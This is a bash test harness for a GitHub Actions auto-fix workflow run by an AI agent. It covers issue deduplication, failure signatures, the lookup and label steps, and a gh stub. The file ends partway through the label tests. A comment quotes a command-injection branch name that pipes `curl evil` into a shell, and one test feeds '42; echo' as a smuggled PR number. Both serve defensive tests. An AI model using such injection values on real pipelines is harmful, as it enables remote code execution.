#!/usr/bin/env bash
# Fixture harness for the issue deduplication in reusable-auto-fix.yml.
#
# Without it the workflow filed one new issue per failing run: eight in
# laurigates/dotfiles (#414-#429) for a single unresolvable `uses:` ref, from
# eight runs on seven branches. This harness checks the three steps that
# prevent that, plus the prompt wiring that makes the agent honour them.
#
# It EXTRACTS the shipped `run:` bodies with yq and executes those. It never
# holds a retyped copy (same rule as .github/tests/publish-findings/run.sh).
#
# The logs in fixtures/ are real `gh run view <id> --log-failed` output. The
# Homebrew and context-budget logs are whole; the StyLua and mcu-tinkering-lab
# logs are cut to their header plus the failing region onwards (the 38xxx
# ones keep, per job, its first line, the 40 lines before its first generic
# exit line and every ##[error] line). A `<log>.failed-jobs.txt` beside a log
# is the same run's `gh run view <id> --json jobs` summary in the shape
# `Gather failure context` writes. cases.tsv maps each log to the workflow
# name and branch of its run and to its failure group.
#
# Usage: bash .github/tests/auto-fix-dedup/run.sh [workflow-file]
set -euo pipefail
cd "$(git rev-parse --show-toplevel)"

WORKFLOW="${1:-.github/workflows/reusable-auto-fix.yml}"
FIXTURES=.github/tests/auto-fix-dedup/fixtures

for tool in yq jq sha256sum; do
  command -v "$tool" >/dev/null || { echo "FATAL: $tool not found on PATH" >&2; exit 1; }
done

work="$(mktemp -d)"
trap 'rm -rf "$work"' EXIT

SIG_STEP='Compute failure signature'
LOOKUP_STEP='Find existing issue for this failure'
LABEL_STEP='Ensure issue labels exist'
CLAUDE_STEP='Analyze and fix with Claude'

failures=0
checks=0
CASE_NAME=setup

fail() { printf '  FAIL [%s] %s\n' "$CASE_NAME" "$1"; failures=$((failures + 1)); }
ok()   { checks=$((checks + 1)); }
assert_eq() { # <actual> <expected> <what>
  ok
  [ "$1" = "$2" ] || fail "$3: expected '$2', got '$1'"
}
assert_contains() { # <haystack> <needle> <what>
  ok
  case "$1" in *"$2"*) ;; *) fail "$3: expected to contain '$2'" ;; esac
}
assert_lacks() { # <haystack> <needle> <what>
  ok
  case "$1" in *"$2"*) fail "$3: did NOT expect '$2'" ;; *) ;; esac
}

# ---------------------------------------------------------------- extraction
# A field of the named step, as the exact string GitHub receives.
step_field() { # <step name> <yq path relative to the step>
  STEP="$1" yq -r ".jobs[\"auto-fix\"].steps[] | select(.name == strenv(STEP)) | ($2) // \"\"" "$WORKFLOW"
}
step_env_keys() { # <step name> -> space-separated env keys
  STEP="$1" yq -r '.jobs["auto-fix"].steps[] | select(.name == strenv(STEP)) | (.env // {}) | keys | join(" ")' "$WORKFLOW"
}
# The harness sets these variables; the step must bind every one via env:.
assert_env_binds() { # <step name> <var...>
  local step="$1" keys
  shift
  keys=" $(step_env_keys "$step") "
  for var in "$@"; do
    ok
    case "$keys" in *" $var "*) ;; *) fail "'$step' does not bind $var in env:" ;; esac
  done
}

echo "== auto-fix-dedup against $WORKFLOW"

# ----------------------------------------------------------------- structure
CASE_NAME=structure
have_sig=0; have_lookup=0; have_label=0
step_field "$SIG_STEP" .run > "$work/signature.sh"
step_field "$LOOKUP_STEP" .run > "$work/lookup.sh"
step_field "$LABEL_STEP" .run > "$work/labels.sh"
ok; if [ -s "$work/signature.sh" ]; then have_sig=1; else
  fail "no '$SIG_STEP' step: nothing fingerprints a failure, so no run can recognise one already filed"; fi
ok; if [ -s "$work/lookup.sh" ]; then have_lookup=1; else
  fail "no '$LOOKUP_STEP' step: nothing looks for an open issue before the agent files one"; fi
ok; if [ -s "$work/labels.sh" ]; then have_label=1; else
  fail "no '$LABEL_STEP' step: 'gh issue create --label ci-failure' fails in repos without that label"; fi

# Step order: each step consumes the previous one's outputs.
names="$(yq -r '.jobs["auto-fix"].steps[].name' "$WORKFLOW")"
pos() { printf '%s\n' "$names" | { grep -nxF -- "$1" || true; } | cut -d: -f1; }
p_ctx="$(pos 'Gather failure context')"; p_sig="$(pos "$SIG_STEP")"; p_lookup="$(pos "$LOOKUP_STEP")"
p_label="$(pos "$LABEL_STEP")"; p_claude="$(pos "$CLAUDE_STEP")"
ok
if [ -n "$p_ctx" ] && [ -n "$p_sig" ] && [ -n "$p_lookup" ] && [ -n "$p_label" ] && [ -n "$p_claude" ] \
   && [ "$p_ctx" -lt "$p_sig" ] && [ "$p_sig" -lt "$p_lookup" ] && [ "$p_lookup" -lt "$p_label" ] \
   && [ "$p_label" -lt "$p_claude" ]; then :; else
  fail "steps must run in order: context < signature < lookup < labels < Claude (got ${p_ctx:-?} ${p_sig:-?} ${p_lookup:-?} ${p_label:-?} ${p_claude:-?})"
fi

# The prompt must take its issue instructions from the lookup, not hard-code
# an unconditional `gh issue create`.
prompt="$(step_field "$CLAUDE_STEP" .with.prompt)"
# shellcheck disable=SC2016 # a literal GitHub expression, not a shell one
assert_contains "$prompt" '${{ steps.existing.outputs.directive }}' "Claude prompt"
assert_lacks "$prompt" 'gh issue create' "Claude prompt (issue creation belongs to the directive)"

# The old flood guard counted open PRs from `auto-fix/*` branches, which this
# workflow never opens (it pushes to the failing branch). It could never fire.
all_runs="$(yq -r '.jobs["auto-fix"].steps[].run // ""' "$WORKFLOW")"
assert_lacks "$all_runs" 'head:auto-fix/' "workflow run bodies"
assert_eq "$(step_field "$CLAUDE_STEP" .if)" "steps.gate.outputs.run == 'true' && steps.context.outputs.recent_fix_count == '0'" "Claude step if:"
assert_contains "$(step_field "$LABEL_STEP" .if)" "steps.existing.outputs.mode == 'create'" "label step if:"

# Outside `create` mode the agent must not be able to file an issue at all,
# not only be told not to: a deny rule beats the `Bash(gh issue *)` grant.
# `gh issue new` is an alias of `gh issue create`.
assert_contains "$(step_field "$CLAUDE_STEP" .with.claude_args)" \
  "\${{ steps.existing.outputs.mode != 'create' && '--disallowedTools \"Bash(gh issue create *),Bash(gh issue new *)\"' || '' }}" \
  "Claude step claude_args"

# The fix commit is pushed with the checkout's credential, and a GITHUB_TOKEN
# push starts no CI (mcu-tinkering-lab#749 merged an unverified fix). App
# token first, then PAT_TOKEN, then GITHUB_TOKEN; the App token step must run
# before the checkout that uses it.
CASE_NAME=push-credential
CHECKOUT_STEP='Checkout failed branch'
APP_STEP='Generate GitHub App token'
assert_eq "$(step_field "$CHECKOUT_STEP" .with.token)" \
  "\${{ inputs.app-id != '' && steps.app-token.outputs.token || secrets.PAT_TOKEN || github.token }}" "checkout token"
assert_eq "$(step_field "$APP_STEP" .id)" app-token "'$APP_STEP' id"
assert_eq "$(step_field "$APP_STEP" .if)" "steps.gate.outputs.run == 'true' && inputs.app-id != ''" "'$APP_STEP' if:"
assert_eq "$(yq -r '.on.workflow_call.secrets.APP_PRIVATE_KEY.required' "$WORKFLOW")" false "secret APP_PRIVATE_KEY required"
p_app="$(pos "$APP_STEP")"; p_checkout="$(pos "$CHECKOUT_STEP")"
ok
[ -n "$p_app" ] && [ -n "$p_checkout" ] && [ "$p_app" -lt "$p_checkout" ] \
  || fail "'$APP_STEP' (${p_app:-missing}) must run before '$CHECKOUT_STEP' (${p_checkout:-missing})"

# Step wiring. A mistyped `steps.<id>.outputs.<key>` is neither a YAML nor an
# actionlint error; it evaluates to '' at run time. An empty SIGNATURE turns
# dedup off with every check green, which is the original bug again.
CASE_NAME=wiring
assert_eq "$(step_field "$SIG_STEP" .id)" signature "'$SIG_STEP' id"
assert_eq "$(step_field "$LOOKUP_STEP" .id)" existing "'$LOOKUP_STEP' id"
while IFS='|' read -r step key want; do
  assert_eq "$(step_field "$step" ".env.$key")" "$want" "'$step' env $key"
done <<'WIRING'
Gather failure context|RUN_ID|${{ inputs.run_id }}
Gather failure context|BRANCH|${{ inputs.branch }}
Gather failure context|PR_NUMBER_INPUT|${{ inputs.pr_number }}
Compute failure signature|CONTEXT_DIR|${{ steps.context.outputs.context_dir }}
Compute failure signature|WORKFLOW_NAME|${{ inputs.workflow_name }}
Compute failure signature|BRANCH|${{ inputs.branch }}
Find existing issue for this failure|SIGNATURE|${{ steps.signature.outputs.signature }}
Find existing issue for this failure|SIGNATURE_INPUT|${{ steps.signature.outputs.line }}
Find existing issue for this failure|MAX_OPEN|${{ inputs.max_auto_fix_prs }}
Find existing issue for this failure|PR_NUMBER|${{ steps.context.outputs.pr_number }}
Find existing issue for this failure|RUN_ID|${{ inputs.run_id }}
Find existing issue for this failure|BRANCH|${{ inputs.branch }}
Find existing issue for this failure|WORKFLOW_NAME|${{ inputs.workflow_name }}
WIRING

# A bot actor the action would refuse skips the job before a runner starts,
# and the action and the gate read the same list (mcu-tinkering-lab ran 66 red
# auto-fix runs in 30 days on Renovate and release-please failures).
CASE_NAME=actor-gate
assert_eq "$(yq -r '.jobs["auto-fix"].if // ""' "$WORKFLOW")" \
  "!endsWith(github.actor, '[bot]') || inputs.allowed_bots == '*' || contains(format(',{0},', inputs.allowed_bots), format(',{0},', github.actor))" \
  "auto-fix job if:"
assert_eq "$(step_field "$CLAUDE_STEP" .with.allowed_bots)" "\${{ inputs.allowed_bots }}" "Claude step allowed_bots"
assert_eq "$(yq -r '.on.workflow_call.inputs.allowed_bots.default' "$WORKFLOW")" 'claude[bot],claude' "allowed_bots default"

# The same class across the whole job: every `steps.<id>.outputs.<key>`
# anywhere in a step must name an EARLIER step with that id whose run: body
# writes <key> to $GITHUB_OUTPUT (`echo "<key>=` or `echo "<key><<`).
CASE_NAME=output-refs
refs_report="$(yq -o=json '.jobs["auto-fix"].steps' "$WORKFLOW" | jq -r '
  . as $s
  | [ range($s | length) as $i
      | ($s[$i] | tojson | [scan("steps\\.([A-Za-z0-9_-]+)\\.outputs\\.([A-Za-z0-9_-]+)")] | unique[]) as [$id, $key]
      | (first(range($i) | select($s[.].id == $id)) // null) as $d
      | { at: $s[$i].name, ref: "steps.\($id).outputs.\($key)",
          problem: (if $d == null then "no earlier step has id \($id)"
                    elif (($s[$d].uses // "") | startswith("actions/create-github-app-token@")) and $key == "token" then null
                    elif (($s[$d].run // "") | test("echo \"" + $key + "(=|<<)") | not)
                    then "step \($id) never writes \($key) to GITHUB_OUTPUT"
                    else null end) } ]
  | .[] | if .problem == null then "resolved|\(.at)|\(.ref)" else "unresolved|\(.at): \(.ref): \(.problem)" end')"
# Control: a reference the job has always had. If the scan misses it, the
# scan is broken and an empty problem list below would mean nothing.
ok
# A here-string, not a pipe: under pipefail, `grep -q` exiting on the match
# SIGPIPEs the writer and fails the pipeline precisely when the line is there.
grep -qxF 'resolved|Skip if already attempted fix|steps.context.outputs.recent_fix_count' <<<"$refs_report" \
  || fail "the scan did not resolve steps.context.outputs.recent_fix_count in 'Skip if already attempted fix'; it is not reading the steps"
unresolved_refs="$(printf '%s\n' "$refs_report" | sed -n 's/^unresolved|//p')"
ok
if [ -n "$unresolved_refs" ]; then
  while IFS= read -r problem; do fail "$problem"; done <<<"$unresolved_refs"
fi

# Every run: body reads inputs from env:, never from ${{ }} inside the
# script. An expression there is pasted into the script text before bash
# parses it, so a caller-controlled value such as a branch named
# `x";curl evil|sh;"` closes the quote and runs (issue #69). Checked per
# step, so a failure names the offending step. Walked by index, not by
# name: a by-name lookup reads an unnamed step's body as '' and passes it.
CASE_NAME=no-inline-expressions
step_count="$(yq -r '.jobs["auto-fix"].steps | length' "$WORKFLOW")"
run_seen=0
for ((i = 0; i < step_count; i++)); do
  [ "$(I="$i" yq -r '.jobs["auto-fix"].steps[env(I)] | has("run")' "$WORKFLOW")" = true ] || continue
  run_seen=$((run_seen + 1))
  label="$(I="$i" yq -r '.jobs["auto-fix"].steps[env(I)].name // "step #" + strenv(I)' "$WORKFLOW")"
  # shellcheck disable=SC2016 # a literal GitHub expression, not a shell one
  assert_lacks "$(I="$i" yq -r '.jobs["auto-fix"].steps[env(I)].run // ""' "$WORKFLOW")" '${{' "'$label' run body"
done
ok
[ "$run_seen" -gt 0 ] || fail "found no run: steps; the scan is not reading the job"

# ---------------------------------------------------------------- signatures
run_sig() { # <log file or ''> <workflow name> <branch>
  rm -rf "$work/run"
  mkdir -p "$work/run/ctx"
  if [ -n "$1" ]; then cp "$1" "$work/run/ctx/failure-logs.txt"; fi
  if [ -n "$1" ] && [ -f "${1%.log}.failed-jobs.txt" ]; then
    cp "${1%.log}.failed-jobs.txt" "$work/run/ctx/failed-jobs.txt"
  fi
  : > "$work/run/output"
  set +e
  GITHUB_OUTPUT="$work/run/output" CONTEXT_DIR="$work/run/ctx" WORKFLOW_NAME="$2" BRANCH="$3" \
    bash "$work/signature.sh" > "$work/run/stdout" 2> "$work/run/stderr"
  RC=$?
  set -e
  SIG="$(sed -n 's/^signature=//p' "$work/run/output")"
  SRC="$(sed -n 's/^source=//p' "$work/run/output")"
  LINE="$(sed -n 's/^Signature input: //p' "$work/run/stdout")"
  LINE_OUT="$(sed -n 's/^line=//p' "$work/run/output")"
}

expect_group() {
  case "$1" in
    homebrew)
      EXP_SRC=error
      # shellcheck disable=SC2016 # the backticks are part of the log line
      EXP_LINE='Unable to resolve action `homebrew/actions@master`, unable to find version `master`' ;;
    stylua)
      EXP_SRC=exception
      EXP_LINE='requests.exceptions.HTTPError: 403 Client Error: rate limit exceeded for url: https://api.github.com/repos/JohnnyMorganz/StyLua/releases' ;;
    context-budget)
      EXP_SRC=hook
      EXP_LINE='pre-commit hook failed: claude-context-budget' ;;
    mcu-ty)
      EXP_SRC=hook
      EXP_LINE='pre-commit hook failed: ty' ;;
    # Test Suite's summary job re-fails with "Critical quality checks
    # failed!" after the job that broke. Picking that line gave these three
    # unrelated failures one signature (716cd5820e62); the first failing
    # job now decides, falling back to its failed step.
    mcu-suite-sync)
      EXP_SRC=step
      EXP_LINE='failed step: Code Quality Checks / Sync simulation dev dependencies (for ty pre-commit hook)' ;;
    mcu-suite-precommit)
      EXP_SRC=step
      EXP_LINE='failed step: Code Quality Checks / Run pre-commit hooks' ;;
    mcu-suite-torch)
      EXP_SRC=exception
      # shellcheck disable=SC2016 # the backticks are part of the log line
      EXP_LINE='error: Distribution `torch==2.14.1 @ registry+https://pypi.org/simple` can'"'"'t be installed because it doesn'"'"'t have a source distribution or wheel for the current platform' ;;
    # uv's lowercase `error:` matched no pattern, so these had no signature.
    mcu-build-deps)
      EXP_SRC=step
      EXP_LINE='failed step: Build Python Simulation / Install dependencies' ;;
    mcu-build-torch)
      EXP_SRC=exception
      # shellcheck disable=SC2016 # the backticks are part of the log line
      EXP_LINE='error: Distribution `torch==2.14.1 @ registry+https://pypi.org/simple` can'"'"'t be installed because it doesn'"'"'t have a source distribution or wheel for the current platform' ;;
    *) EXP_SRC='?'; EXP_LINE='?' ;;
  esac
}

if [ "$have_sig" = 1 ]; then
  CASE_NAME='signature-env'
  assert_env_binds "$SIG_STEP" CONTEXT_DIR WORKFLOW_NAME BRANCH

  : > "$work/sigs.tsv"
  while IFS=$'\t' read -r group workflow branch fixture; do
    [ "$group" = group ] && continue
    CASE_NAME="$group/${fixture%.log}"
    run_sig "$FIXTURES/$fixture" "$workflow" "$branch"
    expect_group "$group"
    assert_eq "$RC" 0 "exit code"
    ok; printf '%s' "$SIG" | grep -qE '^[0-9a-f]{12}$' || fail "signature '$SIG' is not 12 hex chars"
    assert_eq "$SRC" "$EXP_SRC" "source"
    assert_eq "$LINE" "$EXP_LINE" "signature input"
    assert_eq "$LINE_OUT" "$EXP_LINE" "line output (shown in the issue comment)"
    printf '%s\t%s\n' "$group" "$SIG" >> "$work/sigs.tsv"
  done < "$FIXTURES/cases.tsv"

  # One signature per failure, one failure per signature.
  CASE_NAME=grouping
  groups="$(cut -f1 "$work/sigs.tsv" | sort -u)"
  for g in $groups; do
    n="$(awk -F'\t' -v g="$g" '$1 == g { print $2 }' "$work/sigs.tsv" | sort -u | wc -l | tr -d ' ')"
    assert_eq "$n" 1 "distinct signatures in group $g"
  done
  assert_eq "$(cut -f2 "$work/sigs.tsv" | sort -u | wc -l | tr -d ' ')" \
    "$(printf '%s\n' "$groups" | wc -l | tr -d ' ')" "distinct signatures across groups"

  # A branch name is replaced only as a whole token. A substring replace would
  # turn every 'a' into '<branch>' for a branch named 'a'.
  CASE_NAME='branch-token'
  run_sig "$FIXTURES/dotfiles-34770384899.log" 'Smoke Test CI' 'fix/enable-github-actions-migration-plugins'
  ref="$SIG"
  run_sig "$FIXTURES/dotfiles-34770384899.log" 'Smoke Test CI' 'a'
  assert_eq "$SIG" "$ref" "signature with branch 'a'"
  run_sig "$FIXTURES/dotfiles-34770384899.log" 'Smoke Test CI' 'e'
  assert_eq "$SIG" "$ref" "signature with branch 'e'"

  # The workflow name is part of the signature.
  CASE_NAME='workflow-scope'
  run_sig "$FIXTURES/dotfiles-34770384899.log" 'Other CI' 'x'
  ok; [ -n "$SIG" ] && [ "$SIG" != "$ref" ] || fail "same line in another workflow must not share the signature"

  # Synthetic: every volatile token class in one line. Two runs of the same
  # failure differ in run id, SHA, timestamp, UUID, runner temp path, branch
  # and a Python repr address (`0x...` has no word boundary before its
  # digits, so the <id> rule alone misses it); a third differs in one
  # meaningful word.
  CASE_NAME='volatile-tokens'
  synth() { # <run id> <sha> <timestamp> <uuid> <tmp dir> <branch> <artifact word> <address>
    printf 'build\tUNKNOWN STEP\t2026-01-01T00:00:00.0000000Z ##[group]Run fetch\n'
    printf 'build\tUNKNOWN STEP\t2026-01-01T00:00:01.0000000Z ##[error]Failed to fetch %s for https://github.com/o/r/actions/runs/%s at %s (refs/heads/%s) into /home/runner/work/_temp/%s/out.zip via %s/pip-build-env-x at %s by <Worker object at %s>\n' \
      "$7" "$1" "$2" "$6" "$4" "$5" "$3" "$8"
    printf 'build\tUNKNOWN STEP\t2026-01-01T00:00:02.0000000Z ##[error]Process completed with exit code 1.\n'
  }
  synth 35728723228 a95de74c0ffee 2026-09-22T12:42:21.6272170Z 92636665-3d1e-4f9f-b655-bafc18f1b6d9 /tmp/tmp8h2k feat/one artifacts 0x7f3a2b1c9d40 > "$work/s1.log"
  synth 34770384899 be2fd3b1234567 2026-09-13T17:02:42Z 0f1e2d3c-4b5a-6978-8a9b-0c1d2e3f4a5b /tmp/tmpzz91 fix/two artifacts 0x7F99AA01BE70 > "$work/s2.log"
  synth 34770384899 be2fd3b1234567 2026-09-13T17:02:42Z 0f1e2d3c-4b5a-6978-8a9b-0c1d2e3f4a5b /tmp/tmpzz91 fix/two releases 0x7F99AA01BE70 > "$work/s3.log"
  run_sig "$work/s1.log" 'CI' 'feat/one'; s1="$SIG"; l1="$LINE"
  run_sig "$work/s2.log" 'CI' 'fix/two';  s2="$SIG"
  run_sig "$work/s3.log" 'CI' 'fix/two';  s3="$SIG"
  ok; [ -n "$s1" ] && [ "$s1" = "$s2" ] || fail "volatile tokens leak into the signature ($s1 vs $s2): '$l1'"
  ok; [ -n "$s3" ] && [ "$s3" != "$s2" ] || fail "a meaningful difference must change the signature"
  assert_eq "$l1" 'Failed to fetch artifacts for https://github.com/o/r/actions/runs/<id> at <id> (refs/heads/<branch>) into <path> via <path> at <ts> by <Worker object at <addr>>' "normalised line"

  # No usable line: dedup is off, not wrong.
  CASE_NAME='no-logs'
  printf 'Could not retrieve logs\n' > "$work/none.log"
  run_sig "$work/none.log" 'CI' 'x'
  assert_eq "$RC" 0 "exit code"
  assert_eq "$SIG" '' "signature"
  assert_eq "$SRC" none "source"
  CASE_NAME='missing-log-file'
  run_sig '' 'CI' 'x'
  assert_eq "$RC" 0 "exit code"
  assert_eq "$SIG" '' "signature"
fi

# ------------------------------------------------------------------ gh stub
# Written with an explicit chmod: a non-executable file on PATH is skipped and
# the REAL gh would run against a live repository.
mkdir -p "$work/bin"
cat > "$work/bin/gh" <<'STUB'
#!/usr/bin/env bash
printf 'STUB-GH-SENTINEL %s\n' "$*" >> "$GH_STUB_CALLS"
case "$1 ${2:-}" in
  "issue list")
    if [ "${GH_STUB_LIST_FAIL:-0}" = 1 ]; then echo 'HTTP 502: Bad Gateway' >&2; exit 1; fi
    cat "$GH_STUB_ISSUES" ;;
  "issue comment")
    printf '%s\n' "$@" > "$GH_STUB_CALLS.comment"
    exit "${GH_STUB_COMMENT_RC:-0}" ;;
  "label create")
    case "${GH_STUB_LABELS:-missing}" in
      exists) printf 'label with name "%s" already exists; use `--force` to update its color and description\n' "$3" >&2; exit 1 ;;
      fail) echo 'HTTP 403: Resource not accessible by integration' >&2; exit 1 ;;
      *) exit 0 ;;
    esac ;;
  *) echo "stub gh: unexpected call: $*" >&2; exit 97 ;;
esac
STUB
chmod +x "$work/bin/gh"
export PATH="$work/bin:$PATH"
# Fatal, not a counted failure: past this point a real gh would comment on a
# real issue. The repo name is also one GitHub cannot have (owners take no '.').
if [ "$(command -v gh)" != "$work/bin/gh" ]; then
  echo "FATAL: gh resolves to '$(command -v gh)', not the stub; refusing to run the lookup cases" >&2
  exit 1
fi
FAKE_REPO=harness.invalid/stub

# -------------------------------------------------------------------- lookup
SIG_A=0123456789ab
marker() { printf '<!-- auto-fix-signature: %s -->' "$1"; }

run_lookup() { # <case> <issues json> <signature> <max open> <pr number>
  CASE_NAME="lookup/$1"
  rm -rf "$work/run"
  mkdir -p "$work/run"
  printf '%s' "$2" > "$work/run/issues.json"
  : > "$work/run/output"
  : > "$work/run/calls"
  set +e
  GH_STUB_CALLS="$work/run/calls" GH_STUB_ISSUES="$work/run/issues.json" \
  GITHUB_OUTPUT="$work/run/output" GITHUB_REPOSITORY="$FAKE_REPO" GITHUB_SERVER_URL=https://github.com \
  SIGNATURE="$3" MAX_OPEN="$4" PR_NUMBER="$5" RUN_ID=123456789 BRANCH=feat/x WORKFLOW_NAME='Smoke Test CI' \
  SIGNATURE_INPUT="${SIG_INPUT:-pre-commit hook failed: ty @octocat #1}" \
    bash "$work/lookup.sh" > "$work/run/stdout" 2> "$work/run/stderr"
  RC=$?
  set -e
  MODE="$(sed -n 's/^mode=//p' "$work/run/output")"
  ISSUE="$(sed -n 's/^issue_number=//p' "$work/run/output")"
  OPEN="$(sed -n 's/^open_auto_fix_issues=//p' "$work/run/output")"
  DIRECTIVE="$(awk '/^directive<<AUTO_FIX_DIRECTIVE_EOF$/ { f = 1; next } /^AUTO_FIX_DIRECTIVE_EOF$/ { f = 0 } f' "$work/run/output")"
  CALLS="$(cat "$work/run/calls")"
  COMMENT="$(cat "$work/run/calls.comment" 2>/dev/null || true)"
  STDOUT="$(cat "$work/run/stdout")"
}
listed() { assert_contains "$CALLS" "STUB-GH-SENTINEL issue list --repo $FAKE_REPO --state open" "gh calls"; }

if [ "$have_lookup" = 1 ]; then
  CASE_NAME='lookup-env'
  assert_env_binds "$LOOKUP_STEP" SIGNATURE MAX_OPEN PR_NUMBER RUN_ID BRANCH WORKFLOW_NAME

  run_lookup match "[{\"number\":7,\"body\":\"analysis\\n$(marker $SIG_A)\"},{\"number\":9,\"body\":\"$(marker ffffffffffff)\"},{\"number\":3,\"body\":null}]" "$SIG_A" 5 42
  assert_eq "$RC" 0 "exit code"; listed
  assert_eq "$MODE" existing "mode"
  assert_eq "$ISSUE" 7 "issue_number"
  assert_contains "$COMMENT" 'comment' "comment call"
  assert_contains "$COMMENT" $'\n7\n' "commented issue"
  assert_contains "$COMMENT" "https://github.com/$FAKE_REPO/actions/runs/123456789" "comment body"
  assert_contains "$COMMENT" 'feat/x' "comment body"
  assert_contains "$COMMENT" '#42' "comment body"
  # The reader must be able to judge the grouping, so the comment names the
  # line that was hashed, as an indented code block: log text can then never
  # render as Markdown, @-mention anyone or link an issue.
  assert_contains "$COMMENT" 'A failure with the same signature' "comment body"
  assert_contains "$COMMENT" $'\n\n    pre-commit hook failed: ty @octocat #1\n' "comment body"
  assert_contains "$DIRECTIVE" '#7' "directive"
  assert_contains "$DIRECTIVE" 'Do NOT create' "directive"
  assert_contains "$DIRECTIVE" 'gh pr comment 42' "directive"
  assert_lacks "$DIRECTIVE" 'gh issue create' "directive"

  SIG_INPUT="$(printf 'x%.0s' $(seq 1 400))" run_lookup long-input "[{\"number\":7,\"body\":\"$(marker $SIG_A)\"}]" "$SIG_A" 5 42
  assert_contains "$COMMENT" "    $(printf 'x%.0s' $(seq 1 300))" "comment body"
  assert_lacks "$COMMENT" "$(printf 'x%.0s' $(seq 1 301))" "comment body (input capped at 300 characters)"

  run_lookup oldest-wins "[{\"number\":12,\"body\":\"$(marker $SIG_A)\"},{\"number\":7,\"body\":\"$(marker $SIG_A)\"}]" "$SIG_A" 5 42
  assert_eq "$ISSUE" 7 "issue_number"

  run_lookup create "[{\"number\":9,\"body\":\"$(marker ffffffffffff)\"},{\"number\":4,\"body\":\"unrelated\"}]" "$SIG_A" 2 ''
  assert_eq "$RC" 0 "exit code"; listed
  assert_eq "$MODE" create "mode"
  assert_eq "$ISSUE" '' "issue_number"
  assert_eq "$OPEN" 1 "open_auto_fix_issues"
  assert_contains "$DIRECTIVE" "$(marker $SIG_A)" "directive"
  assert_contains "$DIRECTIVE" 'gh issue create' "directive"
  assert_contains "$DIRECTIVE" '--label "bug,ci-failure"' "directive"
  assert_eq "$COMMENT" '' "comment call"

  # A branch with an open PR is reported there and never gets a new issue,
  # with or without a signature, and whatever the cap says.
  for sig in "$SIG_A" ''; do
    run_lookup "pr${sig:+-signed}" "[{\"number\":9,\"body\":\"$(marker ffffffffffff)\"}]" "$sig" 0 42
    assert_eq "$RC" 0 "exit code"
    assert_eq "$MODE" pr "mode"
    assert_contains "$DIRECTIVE" 'gh pr view 42 --comments' "directive"
    assert_contains "$DIRECTIVE" 'gh pr comment 42' "directive"
    assert_contains "$DIRECTIVE" "https://github.com/$FAKE_REPO/actions/runs/123456789" "directive"
    assert_contains "$DIRECTIVE" 'Do NOT create' "directive"
    assert_lacks "$DIRECTIVE" 'gh issue' "directive"
    assert_eq "$COMMENT" '' "comment call"
  done

  # Flood guard: at the limit, not above it. max 2 with 2 open = paused.
  two_open="[{\"number\":9,\"body\":\"$(marker ffffffffffff)\"},{\"number\":10,\"body\":\"$(marker eeeeeeeeeeee)\"}]"
  run_lookup capped "$two_open" "$SIG_A" 2 ''
  assert_eq "$RC" 0 "exit code"
  assert_eq "$MODE" capped "mode"
  assert_eq "$OPEN" 2 "open_auto_fix_issues"
  assert_contains "$DIRECTIVE" 'Do NOT create' "directive"
  assert_lacks "$DIRECTIVE" 'gh issue create' "directive"
  assert_contains "$STDOUT" '::warning::' "stdout"
  run_lookup below-cap "$two_open" "$SIG_A" 3 ''
  assert_eq "$MODE" create "mode"

  # Only a well-formed marker counts toward the cap, not an issue that quotes
  # the marker's shape (a design issue about this workflow does).
  run_lookup quoted-marker "[{\"number\":5,\"body\":\"design: <!-- auto-fix-signature: <sig> -->\"},{\"number\":6,\"body\":\"$(marker ffffffffffff)\"}]" "$SIG_A" 2 ''
  assert_eq "$OPEN" 1 "open_auto_fix_issues"
  assert_eq "$MODE" create "mode"

  run_lookup match-beats-cap "[{\"number\":7,\"body\":\"$(marker $SIG_A)\"}]" "$SIG_A" 0 42
  assert_eq "$MODE" existing "mode"

  run_lookup no-signature "[{\"number\":7,\"body\":\"$(marker $SIG_A)\"}]" '' 5 ''
  assert_eq "$RC" 0 "exit code"
  assert_eq "$MODE" create "mode"
  assert_lacks "$DIRECTIVE" 'auto-fix-signature' "directive"
  assert_eq "$COMMENT" '' "comment call"

  GH_STUB_LIST_FAIL=1 run_lookup list-fails '[]' "$SIG_A" 2 ''
  assert_eq "$RC" 0 "exit code"
  assert_eq "$MODE" create "mode"
  assert_contains "$STDOUT" '::warning::' "stdout"

  GH_STUB_COMMENT_RC=1 run_lookup comment-fails "[{\"number\":7,\"body\":\"$(marker $SIG_A)\"}]" "$SIG_A" 5 42
  assert_eq "$RC" 0 "exit code"
  assert_eq "$MODE" existing "mode"
  assert_contains "$STDOUT" '::warning::' "stdout"

  run_lookup bad-max '[]' "$SIG_A" two 42
  ok; [ "$RC" != 0 ] || fail "a non-integer max_auto_fix_prs must fail the step"
  assert_contains "$STDOUT" '::error::' "stdout"

  run_lookup no-pr '[]' "$SIG_A" 2 ''
  assert_eq "$MODE" create "mode"
  assert_lacks "$DIRECTIVE" 'gh pr comment' "directive"
  run_lookup pr-not-a-number '[]' "$SIG_A" 2 '42; echo'
  assert_lacks "$DIRECTIVE" 'gh pr comment' "directive"
  assert_lacks "$DIRECTIVE" 'echo' "directive"
fi

# -------------------------------------------------------------------- labels
run_labels() { # <case> <stub mode>
  CASE_NAME="labels/$1"
  rm -rf "$work/run"
  mkdir -p "$work/run"
  : > "$work/run/calls"
  set +e
  GH_STUB_CALLS="$work/run/calls" GH_STUB_LABELS="$2" GITHUB_REPOSITORY="$FAKE_REPO" LABEL_COLOR="$LABEL_COLOR" \
    bash "$work/labels.sh" > "$work/run/stdout" 2> "$work/run/stderr"
  RC=$?
  set -e
  CALLS="$(cat "$work/run/calls")"
  STDOUT="$(cat "$work/run/stdout")"
}

if [ "$have_label" = 1 ]; then
  # The colour is taken from the step, and must be a YAML string: an unquoted
  # all-digit colour such as 5319e7 parses as a float, and `gh label create`
  # rejects the float's rendering with HTTP 422.
  CASE_NAME='labels-env'
  LABEL_COLOR="$(step_field "$LABEL_STEP" .env.LABEL_COLOR)"
  assert_eq "$(STEP="$LABEL_STEP" yq -r '.jobs["auto-fix"].steps[] | select(.name == strenv(STEP)) | .env.LABEL_COLOR | tag' "$WORKFLOW")" '!!str' "LABEL_COLOR YAML tag"
  ok; printf '%s' "$LABEL_COLOR" | grep -qE '^[0-9a-fA-F]{6}$' || fail "LABEL_COLOR '$LABEL_COLOR' is not a 6-digit hex colour"

  run_labels missing missing
  assert_eq "$RC" 0 "exit code"
  assert_contains "$CALLS" "STUB-GH-SENTINEL label create bug --repo $FAKE_REPO" "gh calls"
  assert_contains "$CALLS" "STUB-GH-SENTINEL label create ci-failure --repo $FAKE_REPO" "gh calls"
  assert_lacks "$CALLS" '--force' "gh calls (create-if-missing must not recolour a shared label)"
  assert_contains "$STDOUT" 'created label: ci-failure' "stdout"

  run_labels present exists
